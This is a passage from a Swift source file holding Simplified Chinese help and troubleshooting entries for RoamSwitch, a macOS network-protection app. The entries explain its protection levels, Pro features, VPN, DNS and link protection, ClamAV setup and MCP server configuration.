                • 如果辅助程序完全没有回应，标题为“无法确认是否已自动断网”。
                • 当前状态：可能仅通过应用程序防火墙阻止了入站连接，但对外发送并未停止。
                """,
                recommendation: """
                1. 请立即关闭 Wi-Fi，或拔掉网线。
                2. 请处理威胁（结束进程、进行扫描）。
                3. 之后请检查辅助程序的状态（faq_helper_troubleshooting）。
                """
            ),
        ]
    }

    // MARK: - Settings

    private static func settingsZhHans() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "set_trusted_networks",
                title: "管理已注册网络 & 单独设置保护级别",
                summary: "将当前连接的网络注册为「家」「工作」「网络共享」等，并为每个网络设置保护级别（信任 / 标准保护 / 最大锁定）。",
                details: """
                • 注册：菜单「注册当前网络」→「注册为“家”（信任）」「注册为“工作”（网络防护级别：标准保护）」「注册为“共享网络”（网络防护级别：标准保护）」「使用自定义名称注册…」。通过网关的 MAC 地址进行识别。
                • 更改级别：从菜单「当前网络：…」或「已注册网络 (n)」中选择目标网络，然后选择 🟢 / 🟡 / 🔴 级别。
                • 重命名与删除：「重命名…」「解除注册」「删除注册」。
                """,
                recommendation: "建议家中设为「🟢 信任」，工作场所和网络共享设为「🟡 标准保护」。共用的办公室 Wi-Fi 不注册、保持最大锁定使用更为安全。"
            ),
            LocalizedEntry(
                id: "set_away_default_level",
                title: "外出默认保护（未注册网络的保护级别）",
                summary: "选择连接到未注册网络时自动应用的保护级别。初始值为「🔴 最大锁定」。",
                details: """
                • 设置：在菜单「外出默认保护：…」中选择 🟢 信任 / 🟡 标准保护 / 🔴 最大锁定。
                • 影响：还会影响 DNS 威胁防护（仅外出时应用）、VPN 隧道自动连接、网关 ARP/NDP 固定、Bluetooth 自动关闭等以「不受信任的网络」为条件的功能。
                """,
                recommendation: "如果在外出时不使用共享服务或 AirDrop，强烈建议保持最大锁定。"
            ),
            LocalizedEntry(
                id: "set_manual_override",
                title: "手动覆盖 & 防止忘记恢复",
                summary: "需要临时手动更改保护级别时，可以选择期限进行指定。期限结束或网络发生变化后会恢复自动判定，从而防止忘记恢复。",
                details: """
                • 设置：菜单「手动覆盖」→ 级别（🟢 / 🟡 / 🔴）→ 选择期限。
                • 期限：「直到网络断开 (推荐)」「仅1小时」「仅4小时」「直到手动解除」。
                • 解除：「手动覆盖」→「恢复自动判定」，或菜单顶部的「🔄 解除手动指定 (恢复自动)」。
                • 解除气隙隔离时，手动覆盖也会被清除。
                """,
                recommendation: "因演示或开发工作需要临时放宽保护时，请使用「直到网络断开」或「仅1小时」，避免在外出时处于无防护状态。"
            ),
            LocalizedEntry(
                id: "set_pro_default_guards",
                title: "激活 Pro 时自动开启的防护与需手动启用的防护",
                summary: "首次激活 Pro 许可证时，以通知为主、误报少且无需额外权限或设置的自主防御防护会自动开启。可能妨碍正常使用的防护，以及需要额外权限、设置或对外通信的防护，仍需手动启用。此后会尊重用户对各项防护选择的开启 / 关闭状态。",
                details: """
                • 自动开启（仅在首次激活 Pro 时执行一次）：自动阻止未知监听端口、入站端口扫描检测（含对扫描来源 10 分钟的自动封锁）、SSH 暴力破解检测（仅在远程登录开启时工作）、勒索软件诱饵文件检测与熵检测、凭据蜜罐令牌、检测到 ARP 欺骗时自动阻止、XProtect 检测到恶意软件时自动断网、定期日志审计、重要系统文件篡改监控、依赖锁定文件篡改监控、反向Shell实时检测、网络设置变化监控。ARP 与 XProtect 的自动阻断开启时，会显示一次相关提示。
                • Pro 默认开启：网页与邮件保护、监控自动启动注册(LaunchAgent/Daemon)、DNS 威胁防护（仅在外出网络中应用）、链接保护（自动拦截明显的欺诈网站）。
                • 默认关闭（需手动启用）：ClickFix 防护的自动阻断、Docker 风险检测、BadUSB 物理端口防护、USB 存储设备自动阻止、网关 ARP/NDP 固定、Bluetooth 自动关闭、进程执行记录、浏览器凭据访问监控、VPN 隧道、Sensor 配对、实证型漏洞验证、npm 签名验证。它们要么可能妨碍正常使用（断网、输入设备、外接存储、声音），要么需要额外的权限或安装（完全磁盘访问、辅助功能、blueutil），要么需要许可列表等自行设置，要么会与外部服务器通信。DNS 威胁防护的服务商选择为可选项。
                • 免费版也默认开启：剪贴板保护（API 密钥、ClickFix 命令）。
                • 后续新增的防护也会对现有 Pro 用户按每项防护各应用一次默认值。您关闭的防护在重新激活许可证后仍保持关闭。移除许可证后，Pro 专属防护将被停用；原本开启的防护会在下次激活 Pro 时按默认值重新开启。
                • 菜单标记:✅ 表示设置已开启且在运行。🟡 表示只有一部分在运行(辅助程序未连接、系统扩展等待批准、有无法读取的文件)。⚠️ 表示设置已开启但没有运行(Pro 未启用、辅助程序未连接、无法读取输入、没有可监视的对象、诱饵一个都没放成)。原因显示在条目末尾的方括号和悬停说明中。同样的状态就是 `get_guard_status` 中的 liveState 和 liveStateReason。
                • 启动时无法验证许可证:如果保存的许可证无法通过验证(Pro 已过期、为另一台 Mac 签发、签名无效),启动后不久会用一条通知点名那些设置仍开启但已停止的防护。首次启用 Pro 之后,也会用一条通知列出已开启的防护、需要自行开启的防护,以及仍不能运行的原因(辅助程序批准、系统扩展批准、完全磁盘访问权限、登记监视文件夹)。
                • 自我监控(崩溃后自动重启):默认关闭。在菜单的“自我监控…”中同意后,会把应用内的小型监控程序注册为登录项(可能需要在系统设置中批准)。状态显示在菜单和 `get_detection_coverage`(T1685 的 liveState 与 liveStateReason)中。关闭也在同一项中进行,卸载时会一并移除。启用后，监视程序会立即开始运行。如果需要在系统设置中批准，则在批准后运行。
                • 当 macOS 通知未被允许,或通知样式为“无”时,警告不会显示在屏幕上(仍保留在通知历史中)。菜单最上方会出现“通知未被允许…”一行,诊断和通知历史窗口里会出现横幅。首次使用指引中也有一页,讲通知以及之后需要的权限(完全磁盘访问权限、系统扩展、辅助功能、定位服务)。
                """,
                recommendation: "激活 Pro 后，请确认菜单中的 ✅ 标记。与您的使用方式不符的防护（例如不使用 Docker）保持原样即可，并额外启用所需的防护（例如经常使用公共 Wi-Fi 则启用 VPN）。"
            ),
            LocalizedEntry(
                id: "set_usb_whitelist",
                title: "USB / BadUSB 防护设置（键盘允许列表 & 存储设备权限） (Pro)",
                summary: "通过允许列表管理可信键盘和工作中使用的 USB 存储设备，并为存储设备设置「只读」或「读写均可」权限。",
                details: """
                • 打开方式：菜单「端口与设备监控」→「USB / BadUSB 防护设置…」。
                • 键盘：在批准窗口中选择「信任并允许」即可注册。可在设置界面中删除。
                • 存储设备：在连接时的对话框中选择「允许读写」或「以只读方式允许」即可注册。可在设置界面中更改权限或删除。如果在设备未连接时进行了更改，拔出后重新插入即可生效。
                • 即使是已允许的设备，连接时也会执行 ClamAV 扫描。扫描在后台进行，期间设备仍可使用。
                """,
                recommendation: "在处理机密数据的 Mac 上，将注册的存储设备设为「只读」可大幅降低信息泄露的风险。"
            ),
            LocalizedEntry(
                id: "set_watched_folders",
                title: "网页与邮件保护的监控文件夹 (Pro)",
                summary: "可以添加、删除或重置下载保护（FSEvents 监视与自动扫描）的目标文件夹。",
                details: """
                • 默认监控文件夹：`~/Downloads`、`~/Desktop`、`~/Documents`、邮件的下载文件夹。
                • 编辑：菜单「网页与邮件保护（下载文件自动扫描）(Pro)」→「📁 监控目标文件夹」→「⚙️ 管理监控文件夹…」。
                • 重置：「🔄 恢复默认」。
                • 最近的扫描历史（最多显示 5 条）和「清除扫描历史」也在同一菜单中。
                """,
                recommendation: "如果将浏览器或聊天应用的保存位置更改为自定义文件夹，请务必将其添加到监控对象中。"
            ),
            LocalizedEntry(
                id: "set_dns_policy",
                title: "DNS 威胁防护的服务商与应用策略 (Pro)",
                summary: "设置用于拦截恶意域名的安全 DNS 服务商，以及应用的时机（仅外出时 / 始终）。",
                details: """
                • 设置：菜单「DNS 威胁防护（拦截恶意网站与 C2）(Pro)」→「DNS提供商：…」「⚙️ 应用策略」。
                • 服务商：Quad9（自动拦截恶意软件与 C2）/ Cloudflare Security (1.1.1.2) / AdGuard DNS（拦截威胁与广告）/ CleanBrowsing（安全过滤）。
                • 应用策略：「仅在不可信Wi-Fi应用（推荐）」或「在所有网络中始终应用（包含信任网络）」。选择仅外出时，在受信任的网络上会恢复原来的 DNS 设置。
                • 应用状态可以从菜单中的显示打开「网络设置」进行确认。
                """,
                recommendation: "一般使用建议选择 Quad9 与「仅在不可信Wi-Fi应用」的组合。在需要公司内部 DNS 的环境中，请避免始终应用。"
            ),
            LocalizedEntry(
                id: "set_link_guard_modes",
                title: "链接保护的模式、自动更新、系统扩展与临时允许 (Pro)",
                summary: "设置链接保护的运行模式、威胁情报源的自动更新、系统扩展的批准状态，以及误拦截时的允许操作。",
                details: """
                • 模式：在菜单「链接保护（钓鱼连接检测）(Pro)」中选择「关闭」「先询问（无回应则拦截）」「自动拦截明显的钓鱼网站（推荐）」。警告模式仅在系统扩展生效时才能工作。
                • 自动更新：点击「自动更新：开（仅接收）」可切换为关闭。即使关闭，也会依靠随附数据和同形异义字检测运行。情报源的版本和条目数会显示在菜单中。
                • 强制点显示：「强制点：系统扩展（支持 DoH）」「强制点：hosts 回退」「正在启用系统扩展…」「系统扩展错误」。等待批准时会显示「批准系统扩展（打开“系统设置”）…」。
                • 允许与阻止：拦截通知中的「本次允许（5 分钟）」和警告面板中的「允许」都只允许 5 分钟，即使退出并重新打开应用，也会按时结束。警告面板中的「阻止」会被记住。
                """,
                recommendation: "批准系统扩展，并以「自动拦截」＋「自动更新：开」的组合使用效果最佳。"
            ),
            LocalizedEntry(
                id: "set_vpn_backend",
                title: "VPN 隧道的后端设置（WireGuard / Tailscale） (Pro)",
                summary: "选择 VPN 隧道的后端，并设置 WireGuard 配置文件导入、Tailscale 出口节点选择以及终止开关。",
                details: """
                • 打开方式：菜单「端口与设备监控」→「VPN 隧道 (不受信任网络的中间人攻击防护) (Pro)」→「后端」。
                • WireGuard：「导入 WireGuard 配置 (.conf)…」→「在不受信任网络自动连接」。另有「立即连接」「断开」「删除配置」。状态以「🟢 已连接（最后握手 n 秒前）」等形式显示，终止开关始终有效。未安装 `wireguard-tools` 时会显示安装引导。
                • Tailscale：在「出口节点」中选择出口节点（选择「（无 — 保护关闭）」则停用）。另有「刷新候选」「刷新状态」。「终止开关：开（不阻止 HTTPS 和 DNS）」为可选项，默认关闭。HTTPS（443）、DNS、DHCP、ping 以及 Tailscale 使用的 UDP 不会被阻止。
                • 状态显示示例：「⚪️ 未连接（选择“立即连接”即可连接）」「🟡 所选出口节点已离线」。
                """,
                recommendation: "如果已在使用 Tailscale，选择 Tailscale 最为简便；否则使用 VPN 服务商提供的 WireGuard 配置即可。"
            ),
            LocalizedEntry(
                id: "set_language",
                title: "显示语言设置（应用与 MCP 的回答语言）",
                summary: "RoamSwitch 的显示语言可从 10 种语言（日本語·English·简体中文·繁體中文·한국어·Deutsch·Français·Español·Italiano·Português）中选择。MCP 服务器的回答和本知识库也会以相同语言返回。",
                details: """
                • 设置：从菜单「语言 / Language」中选择。选择「跟随系统设置」时将使用 macOS 的首选语言。
                • MCP：MCP 服务器会读取应用中选择的语言。在跟随系统设置且系统语言不受支持时，将以英语回答。
                • `get_app_help` 工具可以通过 `language` 参数单独指定回答语言。可以使用任何语言的关键词进行搜索。
                """,
                recommendation: "如果希望与 AI 助手使用其他语言交流，请使用 `get_app_help` 的 `language` 参数。"
            ),
        ]
    }

    // MARK: - Troubleshooting: setup

    private static func troubleshootingZhHansSetup() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_free_vs_pro",
                title: "免费版与 Pro 永久版的区别",
                summary: "免费版也可以无限期使用根据网络自动切换保护、安全综合诊断等基础防御功能以及各类手动诊断工具。Pro 版将解锁自动隔离、实时防御、自主巡查警告等功能。",
                details: """
                【免费版】
                • 根据 Wi-Fi 和网络自动切换三级 pf 数据包过滤，拒绝外部共享连接并停止 AirDrop，并自动恢复
                • Mac 安全综合诊断、XProtect 运行状态确认与文件/应用安全性诊断
                • 外部公开端口和 USB 设备列表显示
                • 链接安全性诊断、机密信息与 API 密钥泄露手动审计、剪贴板保护
                • 软件包 CVE 照合、实证型漏洞验证、Mac 安全日志审计、通知历史
                • ClamAV 手动扫描与隔离文件管理
                • MCP 服务器集成
                【Pro 永久版（一次性买断 ¥2,980 / $19.99·最多 2 台）】
                • 勒索软件诱饵文件检测＆气隙隔离、XProtect 联动自动阻断、ClickFix 防护
                • 自动阻止未知监听端口、开发服务器外部隔离
                • ARP 欺骗自动阻断、网关 ARP/NDP 固定、VPN 隧道（WireGuard / Tailscale）、Evil Twin 警告
                • BadUSB 键盘防护、USB 存储设备自动阻止
                • 网页与邮件保护（自动扫描、隔离、Pickle 警告）、DNS 威胁防护、链接保护
                • 自动启动注册监控、Docker 风险检测、重要文件篡改监控、定期日志审计
                • Bluetooth 自动关闭、实时威胁通知、自主巡查的警告、病毒库更新与定期扫描、日志 CSV 导出
                """,
                recommendation: "如果需要自动隔离、实时防御或后台监控，请选择 Pro 版。"
            ),
            LocalizedEntry(
                id: "faq_homebrew_clamav",
                title: "ClamAV（病毒检测）的安装与 Homebrew",
                summary: "病毒扫描功能使用开源的「ClamAV」。可通过 Homebrew 安装；即使未安装，XProtect 联动和 RoamSwitch 本体的所有功能也都能正常运行。",
                details: """
                • Homebrew：macOS 的软件包管理工具（https://brew.sh/）。
                • 安装步骤：
                  1. 在终端中运行 Homebrew 的官方安装命令（见 https://brew.sh/）。
                  2. 运行 `brew install clamav`。也可以从菜单中的「📥 通过 Homebrew 安装 ClamAV…」打开安装引导。
                  3. 执行菜单「🛡️ ClamAV (免费防病毒)」→「🔄 立即更新病毒特征库」。
                • 安装后可用的功能：快速扫描（下载 / 桌面）、指定文件夹扫描、网页与邮件保护和 USB 存储设备扫描、自主巡查的定期扫描。
                • 即使没有 ClamAV：数据包过滤、端口监视、链接诊断、静态特征检测等仍可正常运行。
                """,
                recommendation: "如果希望自动扫描下载文件和 USB 存储设备，建议安装 Homebrew 和 ClamAV。"
            ),
            LocalizedEntry(
                id: "faq_blueutil_setup",
                title: "Bluetooth 自动关闭 (Pro) 与 blueutil 的安装",
                summary: "在外出时自动关闭 Bluetooth 的功能需要安装开源工具 `blueutil`。",
                details: """
                • 背景：macOS 没有供应用切换 Bluetooth 电源的公开 API，因此使用 CLI 工具 `blueutil`。
                • 安装步骤：
                  1. 在终端中运行 `brew install blueutil`（也可以通过菜单中的「📥 通过 Homebrew 安装 blueutil…」完成）。
                  2. 启用菜单「端口与设备监控」→「在不受信任的网络自动关闭 Bluetooth (Pro)」。
                • 未安装时：不会影响其他功能。菜单中会显示「🔵 Bluetooth 自动关闭（未安装）」。
                """,
                recommendation: "如果希望避免在公共 Wi-Fi 环境中被无线信号追踪或受 Bluetooth 漏洞影响，请运行 `brew install blueutil` 并启用此功能。"
            ),
            LocalizedEntry(
                id: "faq_helper_troubleshooting",
                title: "显示「⚠️ 辅助程序未连接」时的处理方法",
                summary: "无法与特权辅助程序（RoamSwitchHelper）通信时的恢复步骤。",
                details: """
                1. 选择菜单中的「⚠️ 批准助手…」，按照显示的步骤进行批准。
                2. 打开「系统设置」→「通用」→「登录项与扩展」，在「允许在后台运行」列表中确认 RoamSwitchHelper 已打开。
                3. 请确认 RoamSwitch 位于「应用程序」文件夹中（faq_install_location）。
                4. 请点击引导界面中的「重试注册助手」。
                5. 如果仍未改善，请在终端中运行 `sudo killall RoamSwitchHelper` 重启辅助程序（launchd 会自动重新启动它），然后重启 RoamSwitch。
                """,
                recommendation: "如果 macOS 更新后辅助程序停止响应，请先检查登录项中的开关，然后尝试 `sudo killall RoamSwitchHelper`。"
            ),
            LocalizedEntry(
                id: "faq_install_location",
                title: "应用的放置位置（在「应用程序」文件夹以外启动时）",
                summary: "macOS 不允许为「应用程序」文件夹以外的应用注册特权辅助程序，因此必须将 RoamSwitch 放在 `/Applications` 或 `~/Applications` 中启动。",
                details: """
                • 无法注册的位置：下载文件夹或桌面、磁盘映像（.dmg）仍处于挂载状态、被 Gatekeeper 的「App Translocation」移至临时只读区域的状态。
                • 自动引导：启动时的引导流程会检查放置位置，并提示「移动到「应用程序」并重新启动」或「在访达中打开「应用程序」」。
                • 移动后：请点击「重新检查」，或重启应用后再批准助手。
                """,
                recommendation: "请从磁盘映像将 RoamSwitch 拖到「应用程序」文件夹中，并从那里启动。"
            ),
            LocalizedEntry(
                id: "faq_system_extension_approval",
                title: "如何批准链接保护的系统扩展",
                summary: "要让链接保护以最佳方式运行（支持 DoH、警告模式），需要批准内容过滤系统扩展。批准前将以 /etc/hosts 回退方式运行。",
                details: """
                • 批准步骤：菜单「链接保护（钓鱼连接检测）(Pro)」→「批准系统扩展（打开“系统设置”）…」→「系统设置」→「通用」→「登录项与扩展」中允许 RoamSwitch 的网络扩展。
                • 批准后：菜单中的显示会变为「强制点：系统扩展（支持 DoH）」。
                • 显示「系统扩展错误」时：请确认应用位于「应用程序」文件夹中，然后重新选择一次链接保护的模式即可重试。
                • 此方式无需 Apple 审核或申请权限（entitlement）（使用 Developer ID 签名并已公证）。
                • 忘了批准时:等待批准 10 分钟后会收到通知,菜单中的链接保护项会带有 🟡。可随时从菜单的“批准系统扩展(打开系统设置)…”打开。批准之前只靠 /etc/hosts 列表运行。
                """,
                recommendation: "为了在浏览器使用 DNS over HTTPS 时也能可靠地提供保护，建议批准系统扩展。"
            ),
            LocalizedEntry(
                id: "faq_mcp_setup",
                title: "MCP 服务器的配置方法（Claude Desktop / Claude Code 等）",
                summary: "将 RoamSwitch 内置的 MCP 服务器注册到支持 MCP 的 AI 客户端的方法。",
                details: """
                • 二进制路径：`/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Claude Desktop：在 `~/Library/Application Support/Claude/claude_desktop_config.json` 的 `mcpServers` 中，将二进制路径添加为 `command`。
                • Claude Code：`claude mcp add roamswitch /Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • 其他客户端（如 Codex CLI 等）的步骤：https://roamswitch.com/mcp-setup.html
                • 回答语言：遵循应用的「语言 / Language」设置。`get_app_help` 可通过 `language` 参数单独指定。
                • 与 MCP 服务器的通信仅通过本地 stdio 进行。会与外部主机通信的 MCP 工具有两个：仅限 Pro 且需主动开启的 `run_npm_audit_signatures`（npm 注册表），以及开启网络检查之后的 `audit_url_safety`（沿链接的重定向发送 HEAD 请求，并对邮箱地址做 DNS 查询；默认关闭）。`run_active_vuln_scan` 探测 127.0.0.1，`get_exposed_ports` 对每个对外开放的端口向 127.0.0.1 发送一次 HTTP GET 以读取响应头。诊断类工具为了查询默认网关的 MAC 地址，可能向局域网内的网关发送一次 ICMP ping。
                """,
                recommendation: "注册后，只需让 AI「用 RoamSwitch 检查一下这台 Mac 当前的安全状态」，它就会为您讲解综合诊断的结果。"
            ),
        ]
    }

    // MARK: - Troubleshooting: operation

    private static func troubleshootingZhHansOperation() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_network_cut_off",
                title: "突然无法连接互联网（气隙隔离·保护级别）",
                summary: "可能是 RoamSwitch 的紧急气隙隔离或最大锁定导致通信中断。以下是确认原因的方法和解除步骤。",
                details: """
                • 确认：请查看是否显示了紧急弹窗，以及通知历史中是否有「紧急自动防护触发」「XProtect」「ARP 欺骗」「检测到可疑命令执行」等通知。Wi-Fi 无线也可能已被关闭。
                • 解除：请通过紧急弹窗中的解除按钮或通知进行解除。通信和 Wi-Fi 无线将会恢复。
                • 自动恢复：低置信度的触发（如 ClickFix）即使不解除，辅助程序的故障保护也会在最多 10 分钟后自动恢复。高置信度的触发（勒索软件诱饵文件、XProtect 检测）不会自动放开：最长 1 小时后转入降级模式，直到您从紧急弹窗或通知中解除。应用退出、崩溃或 Mac 重启后同样如此。
                • 刚启动时：Mac 刚启动后，最多 90 秒内可能会因启动闸门而限制通信。
                • 隔离以外的原因：最大锁定会阻止入站连接，但不会妨碍正常的出站通信（如浏览网页）。另请检查 VPN 的终止开关（隧道断开期间）、DNS 威胁防护的 DNS 以及链接保护的拦截。
                """,
                recommendation: "隔离触发后，请查看引发隔离的通知，确认安全后再解除。如果频繁误触发，可以从菜单中单独关闭相应的防护。"
            ),
            LocalizedEntry(
                id: "faq_quarantine_false_positive",
                title: "下载文件因误报被隔离时的还原步骤",
                summary: "自制脚本或开发用二进制文件因误报被隔离时，进行还原和扫描排除的步骤。",
                details: """
                1. 打开菜单「恶意软件防护」→「📦 管理隔离文件…」。
                2. 从隔离中的文件里选择目标（会显示原路径、威胁名称和隔离时间）。
                3. 如果确定是误报，请点击「排除并还原」。文件将回到原位置，该路径今后将不再被扫描。如果只想还原一次，请点击「还原」。
                4. 如需撤销排除，请在同一界面的「已从扫描中排除的路径」中点击「取消排除」。
                5. 如果想按文件夹取消监控，请在网页与邮件保护的「⚙️ 管理监控文件夹…」中进行调整。
                """,
                recommendation: "对于无法判断是否真正安全的文件，请不要还原，而是选择「彻底删除」。"
            ),
            LocalizedEntry(
                id: "faq_eicar_test",
                title: "放置了 EICAR 测试文件却没有收到通知",
                summary: "这是设计如此。EICAR 测试签名是无害的测试用途，因此不会显示通知横幅，也不会隔离。检测记录会保留在通知历史中。",
                details: """
                • 确认方法：请在菜单「Mac 安全综合诊断」→「🔔 通知历史…」中确认是否记录了「🧪 检测到 EICAR 测试签名（无害）」。
                • 文件的处理：文件会原样保留在原位置。
                • 如果想确认实际的警告路径：请使用菜单底部的「勒索软件防御模拟」「恶意软件检测联动 Air-Gap 模拟」「Docker 风险检测模拟」。
                """,
                recommendation: "测试结束后，请删除 EICAR 文件。"
            ),
            LocalizedEntry(
                id: "faq_dev_server_blocked",
                title: "自己的开发服务器或局域网接收类应用无法从外部连接",
                summary: "可能是自动阻止未知监听端口功能阻止了新开始对外公开的程序。从 Mac 本机仍可正常访问。",
                details: """
                • 确认：请查看通知历史中是否记录了「🚨 已自动阻止未知的监听端口」。
                • 允许：通过通知中的「允许」按钮，或菜单「外部公开端口」→ 目标端口 → 端口诊断界面进行允许。允许以可执行文件为单位永久有效。
                • 与手动隔离的区别：通过「执行外部隔离」自行隔离的端口，请在端口诊断界面中点击「解除隔离」恢复。
                • 保护级别：在最大锁定的网络上，防火墙会阻止入站连接本身。如果希望允许局域网内访问，请注册该网络并将其设为标准保护或信任。
                """,
                recommendation: "LocalSend、Syncthing 等常用的局域网接收类应用只需允许一次，之后就不会再被阻止。"
            ),
            LocalizedEntry(
                id: "faq_link_guard_false_block",
                title: "链接保护阻止了正规网站 / 连接被暂停",
                summary: "链接保护误拦截了网站，或在警告模式下暂停了连接时的处理方法。",
                details: """
                • 临时允许：拦截通知中的「本次允许（5 分钟）」，或警告面板中的「允许」。两者都只持续 5 分钟。
                • 会被记住的选择：只有警告面板中的「阻止」会被记住。「允许」只持续 5 分钟。
                • 暂停的连接被自动阻断：警告模式下若约 8 秒内未回答就会阻断（故障关闭）。阻断结果不会缓存，因此重新加载页面后会再次显示确认。
                • 看不到通知：当 macOS 的通知样式为横幅时，按钮可能被隐藏，因此还会显示最前端的面板。在专注模式等情况下，请查看通知历史。
                • 临时停用：将模式更改为「关闭」。「先询问（无回应则拦截）」仍会暂停匹配的连接，因此不能停用该功能。
                """,
                recommendation: "如果工作工具反复被拦截，请先确认域名没有错误或拼写错误，再进行允许。"
            ),
            LocalizedEntry(
                id: "faq_keyboard_blocked",
                title: "外接键盘无法输入（BadUSB 防护）",
                summary: "BadUSB 物理端口防护正在将不在允许列表中的键盘输入视为待批准而进行拦截。",
                details: """
                • 批准：请在显示的「⚠️ 检测到未知 USB 设备 / 键盘」窗口中点击「信任并允许」（可使用内置键盘或触控板操作）。
                • 找不到窗口：拔出设备后重新插入即可再次显示。
                • 扩展坞或 KVM：内置键盘功能的设备也在检测范围内。如果是您自己的设备，请予以允许。
                • 辅助功能权限：设备独占失败时的替代拦截方式会使用辅助功能权限。
                • 撤销允许：可以在「USB / BadUSB 防护设置…」中删除。
                """,
                recommendation: "出现「自动化(脚本)输入的迹象」警告的设备，请勿允许，并将其拔下。"
            ),
            LocalizedEntry(
                id: "faq_vpn_troubleshooting",
                title: "VPN 隧道无法连接 / 无法通信",
                summary: "WireGuard 或 Tailscale 后端的 VPN 隧道无法正常工作时的检查事项。",
                details: """
                • WireGuard：请确认是否已安装 `brew install wireguard-tools`，以及是否已导入 `.conf`。如果显示「🟡 无响应（最后握手 n 秒前）」，请检查 VPN 服务器端或配置文件中的密钥和端点。由于终止开关处于启用状态，在隧道建立之前将无法通信。
                • Tailscale：请确认是否已安装 CLI 版并完成登录（VPN 菜单会显示不能使用的原因和处理方法），以及是否已选择出口节点。如果显示「🟡 所选出口节点已离线」，请选择其他节点。
                • App Store 版 Tailscale：无法从应用外部设置出口节点，请在 Tailscale 应用中选择出口节点。
                • Tailscale 的终止开关：在某些环境下会妨碍 Tailscale 自身的连接，如果无法连接请将其关闭。
                • 在受信任的网络上自动断开属于正常行为。
                """,
                recommendation: "请先查看菜单中的状态显示：WireGuard 请查看握手情况，Tailscale 请查看出口节点的状态。"
            ),
            LocalizedEntry(
                id: "faq_log_audit_repeated_alerts",
                title: "日志审计的通知反复出现",
                summary: "同一种类的通知持续出现，是因为该种类的日志持续出现。无法判断种类的统计异常不会通知。",
                details: """
                • 同一种类持续出现时：通知中的“同类日志过去的频率”可以看出与平时的差别。过去的频率经 3 次检查后学习完成。
                • 不会通知的内容：无法判断种类的新模式和频率激增。可在通知历史的“日志审计：无法分类的新模式：N”中查看。
                • 常见原因：sudo 或登录密码输错、来自外部的 SSH 密码尝试、更新后应用崩溃。
                • 想要停止时：请在菜单中关闭“定期日志审计 (Pro)”（手动日志审计仍可使用）。
                """,
                recommendation: "如果 SSH 登录失败持续出现，且不需要远程登录，请在“系统设置”>“通用”>“共享”中关闭它。"
            ),
            LocalizedEntry(
                id: "faq_zero_telemetry",
                title: "Zero Telemetry（零外部发送）的隐私设计",
                summary: "RoamSwitch 和 MCP 服务器不会将诊断结果、URL、端口信息、日志或文件内容发送到外部服务器。仅在以下明确列出的例外情况下进行通信。",
                details: """
                • 完全本地：综合诊断、端口监视、链接诊断、机密信息审计、日志审计、病毒检测和 MCP 通信全部在本机内完成。
                • 通信例外：
                  - 许可证的激活与解除（仅在用户操作时），以及打开购买页面的操作
                  - 应用更新检查（Sparkle）
                  - ClamAV 病毒库更新（`freshclam`）
                  - 手动链接检查（仅在点击时，向输入的 URL 及其重定向目标发送 HEAD 请求；检查电子邮件地址时，还会查询该域名的 MX、SPF 和 DMARC DNS 记录；不会向分析 API 或开发者发送任何内容）
                  - MCP 工具 `audit_url_safety`（仅在您于链接检查窗口中打开其网络检查时，默认关闭）：对 AI 交来的链接，发送与手动链接检查相同的 HEAD 请求和 DNS 查询，绝不发往内部地址
                  - 在「打开链接前先检查」（Pro，默认关闭）中点击短链接（22 个名称）时，向短链接服务发送一次 HEAD（只读取跳转目标，不连接目标页面，不记录 URL 和目标，也不向开发者发送任何内容）
                  - 获取链接保护的威胁情报源、软件包 CVE 映射和漏洞 CVE 映射（威胁情报源每天一次、映射约每周一次；仅接收、签名验证、不发送标识符；链接保护的自动更新可以关闭）
                  - 与用户配置的 VPN、安全 DNS 服务商之间的正常通信
                  - 实证型漏洞验证向 127.0.0.1（本 Mac）发送的非破坏性探测
                  - npm 签名验证（选择性启用，仅限 Pro）运行时会连接 registry.npmjs.org
                • 代码中不存在遥测或使用情况收集。辅助程序未批准提醒等功能也仅通过本机内的计数实现。
                • 对获取数据的检查：威胁情报源、CVE 映射和 Web 规则，都会先验证带签名的清单（manifest）再使用。生成日期早于 60 天、晚于 1 天之后的清单，以及比当前已安装版本更旧的版本，都不使用。签名密钥可以通过清单进行更换和吊销，已吊销或已过期密钥的签名不予接受。特权辅助程序会用自己的记录重新验证链接保护的列表。这些检查不进行任何通信。
                """,
                recommendation: "即使在高度机密的工作环境或个人开发环境中，也可以放心使用，无需担心信息泄露。"
            ),
            LocalizedEntry(
                id: "feat_diagnostic_statuses",
                title: "诊断各项目的状态(合格、需处理、无法确认、不适用)与分数的含义",
                summary: "安全诊断的每个项目是合格、需处理(不合格)、无法确认或不适用之一。无法确认和不适用的项目既不算合格也不算不合格,不计入分数。分数是在可判定的项目中合格项目所占的比例。",
                details: """
                • 合格表示达到标准,需处理表示未达到标准并附有改进建议。
                • 无法确认表示在这台 Mac 上无法做出可靠的判定,并非失败。原因以与语言无关的代码给出(get_security_report 的 `inconclusiveReason`,verify_security_findings 的 `reason`)。helper_unavailable:特权辅助程序未连接,无法读取 sudoers 审计这类需要 root 的项目。location_unavailable:读取 Wi-Fi 需要位置信息权限。gateway_unknown 和 no_baseline:ARP 检查没有默认网关,或没有可比较的受信任基准。tool_failed:检查所用的命令失败(例如开放端口列表)。not_verifiable:设置不是标准形式,无法断定为启用或禁用(例如 SIP 的自定义配置)。not_measured:尚未测量。
                • 不适用表示该项目在当前情况下不适用(例如在受信任的网络上有意关闭了保护)。
                • 分数 = 合格项目 ÷ 可判定项目(合格 + 需处理),再加上由设置预设切换的各项保护。无法读取的项目不会体现在分数中,因此请先减少无法确认的项目,再看分数。
                """,
                recommendation: "请按原因代码消除原因:连接特权辅助程序,为读取 Wi-Fi 授予 RoamSwitch 位置信息权限,然后刷新诊断。使用 MCP 时,向 verify_security_findings 指定 checkIds,即可只重新评估这些项目。"
            ),
            LocalizedEntry(
                id: "feat_open_url_check",
                title: "打开链接前的检查(切换默认网页浏览器) (Pro)",
                summary: "在任何应用(邮件、PDF、聊天工具等)中点击的链接，会在浏览器打开之前，用完整的 URL(包括路径和查询)进行检查。只有可疑的链接会先弹出确认窗口，其余的直接交给原来的默认浏览器。默认关闭。",
                details: """
                • 开启后，RoamSwitch 成为默认网页浏览器(macOS 会请你确认)。会记住原来的浏览器，关闭后恢复。
